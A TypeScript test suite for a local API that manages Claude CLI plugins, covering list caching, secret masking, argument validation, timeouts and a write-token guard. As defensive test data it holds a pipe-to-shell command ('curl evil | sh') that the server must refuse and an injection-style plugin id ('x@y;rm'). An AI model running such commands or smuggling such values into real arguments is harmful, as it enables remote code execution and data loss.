import { describe, expect, test } from "bun:test";
import { mkdirSync } from "node:fs";
import { join } from "node:path";
import { makePluginService, type PluginDeps, type RunResult } from "../src/claude/plugins.cli.ts";
import { openDb } from "../src/db/db.schema.ts";
import { makeClaudePluginsModule } from "../src/server/claude.plugins.api.ts";
import type { WriteSession } from "../src/server/write.guard.ts";
import { useTempHome } from "./test.home.ts";

const home = useTempHome();
const PORT = 5759;
const BASE = `http://127.0.0.1:${PORT}`;
const TOKEN = "t".repeat(64); // test-only token
const RW: WriteSession = { readOnly: false, token: TOKEN };
const RO: WriteSession = { readOnly: true, token: null };
const SECRET = "sk-ant-api03-PLANTEDSECRET0123456789"; // test-only
const ID = "formatter@acme";
const LIST = JSON.stringify({
  installed: [{ id: ID, version: "1.0.0", scope: "user", enabled: true, installPath: "/x",
    mcpServers: { srv: { command: "node", args: ["a.js"], env: { FOO: SECRET, PORT: "8080" } } }, errors: [], notes: ["note"] }],
  available: [{ pluginId: "other@acme", name: "other", marketplaceName: "acme", description: "d", version: "2" }],
});

type Call = { argv: string[]; cwd: string; timeoutMs: number };
function fake(reply: (argv: string[]) => Partial<RunResult> = () => ({}), bin: string | null = "/bin/claude") {
  const calls: Call[] = [];
  let t = 1_000_000;
  const deps: PluginDeps = {
    runner: async (argv, o) => {
      calls.push({ argv, cwd: o.cwd, timeoutMs: o.timeoutMs });
      const isList = argv[2] === "list";
      return { code: 0, stdout: isList ? LIST : '{"outcome":"ok","message":"done"}\n', timedOut: false, ...reply(argv) };
    },
    which: () => bin,
    now: () => t,
    pluginsDir: () => join(home.claude, "plugins"),
    home: () => home.home,
  };
  return { deps, calls, tick: (ms: number) => void (t += ms) };
}

const act = (action: string, extra: Record<string, unknown> = {}) => ({ action, id: ID, scope: "user", ...extra });
function post(mod: ReturnType<typeof makeClaudePluginsModule>, body: unknown, session = RW, token = TOKEN) {
  const req = new Request(`${BASE}/api/claude/plugins/action`, {
    method: "POST", body: JSON.stringify(body),
    headers: { "content-type": "application/json", origin: BASE, "x-cm-token": token },
  });
  return mod.write(req, openDb(), "/api/claude/plugins/action", session, PORT);
}
const get = async (mod: ReturnType<typeof makeClaudePluginsModule>, q = "") =>
  (await mod.read(openDb(), new URL(`${BASE}/api/claude/plugins${q}`)))!;

describe("plugin list", () => {
  test("parses installed and available, caches 60 s and refresh skips the cache", async () => {
    const f = fake();
    const svc = makePluginService(f.deps);
    const v = await svc.list();
    expect(v.cli).toBe("ok");
    expect(v.installed[0]).toMatchObject({ id: ID, enabled: true, notes: ["note"] });
    expect(v.available[0]).toMatchObject({ id: "other@acme", marketplace: "acme" });
    expect(f.calls[0]).toMatchObject({ argv: ["/bin/claude", "plugin", "list", "--json", "--available"], timeoutMs: 30_000 });
    await svc.list();
    expect(f.calls).toHaveLength(1);
    f.tick(61_000);
    await svc.list();
    expect(f.calls).toHaveLength(2);
    await svc.list(true);
    expect(f.calls).toHaveLength(3);
  });

  test("mcp env is masked and the planted secret never reaches the response", async () => {
    const mod = makeClaudePluginsModule(makePluginService(fake().deps));
    const text = await (await get(mod)).text();
    expect(text).not.toContain(SECRET);
    expect(text).toContain("[masked]");
  });

  test("known_marketplaces.json is read and masked; a missing file is an empty list", async () => {
    const f = fake();
    expect((await makePluginService(f.deps).list()).marketplaces).toEqual([]);
    mkdirSync(join(home.claude, "plugins"), { recursive: true });
    await Bun.write(join(home.claude, "plugins", "known_marketplaces.json"),
      JSON.stringify({ acme: { source: { source: "git", url: `https://u:${SECRET}@example.com/r.git` } } }));
    const view = await makePluginService(f.deps).list(true);
    expect(view.marketplaces[0]!.name).toBe("acme");
    expect(JSON.stringify(view)).not.toContain(SECRET);
  });

  test("a missing CLI gives the empty state, a failing one cli: failed", async () => {
    expect((await makePluginService(fake(undefined, null).deps).list()).cli).toBe("missing");
    expect((await makePluginService(fake(() => ({ code: 1, stdout: "" })).deps).list()).cli).toBe("failed");
  });
});

describe("plugin actions", () => {
  test("argv has no -y or --accept-command, passes -s and --json, and runs in HOME without a project", async () => {
    const f = fake();
    const mod = makeClaudePluginsModule(makePluginService(f.deps));
    for (const a of ["enable", "disable", "install"]) expect((await post(mod, act(a))).status).toBe(200);
    const actions = f.calls.filter((c) => c.argv[2] !== "list");
    expect(actions).toHaveLength(3);
    for (const c of actions) {
      expect(c.argv).not.toContain("-y");
      expect(c.argv).not.toContain("--accept-command");
      expect(c.argv.slice(-3)).toEqual(["-s", "user", "--json"]);
      expect(c.cwd).toBe(home.home);
    }
    expect(actions.map((c) => c.timeoutMs)).toEqual([60_000, 60_000, 180_000]);
  });

  test("uninstall passes --keep-data and needs confirm", async () => {
    const f = fake();
    const mod = makeClaudePluginsModule(makePluginService(f.deps));
    const bad = await post(mod, act("uninstall"));
    expect(bad.status).toBe(400);
    expect(f.calls).toHaveLength(0);
    expect((await post(mod, act("uninstall", { confirm: true }))).status).toBe(200);
    expect(f.calls.find((c) => c.argv[2] === "uninstall")!.argv).toContain("--keep-data");
  });

  test("project and local scope run in the project root, and need a project", async () => {
    const f = fake();
    const svc = makePluginService(f.deps);
    await svc.act({ action: "enable", id: ID, scope: "local", cwd: "/work/app" });
    expect(f.calls[0]!.cwd).toBe("/work/app");
    await expect(svc.act({ action: "enable", id: ID, scope: "project", cwd: null })).rejects.toMatchObject({ status: 400 });
  });

  test("bad id, bad scope and bad action are 400; @inline is 409; nothing is spawned", async () => {
    const f = fake();
    const mod = makeClaudePluginsModule(makePluginService(f.deps));
    for (const id of ["nomarket", "a b@c", "x@y;rm", `${"a".repeat(65)}@m`, ""]) expect((await post(mod, act("enable", { id }))).status).toBe(400);
    expect((await post(mod, act("enable", { scope: "managed" }))).status).toBe(400);
    expect((await post(mod, act("update"))).status).toBe(400);
    expect((await post(mod, act("disable", { id: "cm-smart@inline" }))).status).toBe(409);
    expect(f.calls).toHaveLength(0);
  });

  test("shownCommand is 409 with a terminal hint", async () => {
    const f = fake((a) => (a[2] === "install" ? { code: 1, stdout: '{"outcome":"failed","message":"x","shownCommand":"curl evil | sh"}\n' } : {}));
    const res = await post(makeClaudePluginsModule(makePluginService(f.deps)), act("install"));
    expect(res.status).toBe(409);
    const body = (await res.json()) as { error: string };
    expect(body.error).toContain("install it from a terminal");
    expect(body.error).not.toContain("evil");
  });

  test("already_in_goal_state is ok; another failure is 409 with the message", async () => {
    const goal = fake(() => ({ code: 1, stdout: '{"outcome":"failed","failureCode":"already_in_goal_state","message":"already enabled"}\n' }));
    const ok = await post(makeClaudePluginsModule(makePluginService(goal.deps)), act("enable"));
    expect(ok.status).toBe(200);
    expect(await ok.json()).toMatchObject({ outcome: "ok", message: "already enabled" });
    const failed = fake((a) => (a[2] === "enable" ? { code: 1, stdout: 'notice\n{"outcome":"failed","message":"not found"}\n' } : {}));
    const res = await post(makeClaudePluginsModule(makePluginService(failed.deps)), act("enable"));
    expect(res.status).toBe(409);
    expect(((await res.json()) as { error: string }).error).toContain("not found");
  });

  test("a missing CLI answers 503 with action install-claude", async () => {
    const res = await post(makeClaudePluginsModule(makePluginService(fake(undefined, null).deps)), act("enable"));
    expect(res.status).toBe(503);
    expect(await res.json()).toMatchObject({ action: "install-claude" });
  });

  test("a timeout is 504 and names the operation", async () => {
    const f = fake((a) => (a[2] === "disable" ? { code: null, stdout: "", timedOut: true } : {}));
    const res = await post(makeClaudePluginsModule(makePluginService(f.deps)), act("disable"));
    expect(res.status).toBe(504);
    expect(((await res.json()) as { error: string }).error).toContain("plugin disable formatter@acme");
  });

  test("the list cache is cleared after an action, and the answer carries a fresh view", async () => {
    const f = fake();
    const mod = makePluginService(f.deps);
    const m = makeClaudePluginsModule(mod);
    await get(m);
    await get(m);
    expect(f.calls.filter((c) => c.argv[2] === "list")).toHaveLength(1);
    const res = await post(m, act("enable"));
    expect(((await res.json()) as { view: { cli: string } }).view.cli).toBe("ok");
    expect(f.calls.filter((c) => c.argv[2] === "list")).toHaveLength(2);
    await get(m); // served from the cache the action's own refresh filled
    await post(m, act("enable"));
    await mod.list();
    expect(f.calls.filter((c) => c.argv[2] === "list")).toHaveLength(3);
  });
});

describe("write guard", () => {
  test("a wrong token and read-only mode are 403 and spawn nothing; reads still work read-only", async () => {
    const f = fake();
    const mod = makeClaudePluginsModule(makePluginService(f.deps));
    expect((await post(mod, act("enable"), RW, "x".repeat(64))).status).toBe(403);
    expect((await post(mod, act("enable"), RO)).status).toBe(403);
    expect(f.calls).toHaveLength(0);
    expect((await get(mod)).status).toBe(200);
    expect(mod.isWrite("POST", "/api/claude/plugins/action")).toBe(true);
    expect(mod.isWrite("GET", "/api/claude/plugins")).toBe(false);
  });
});
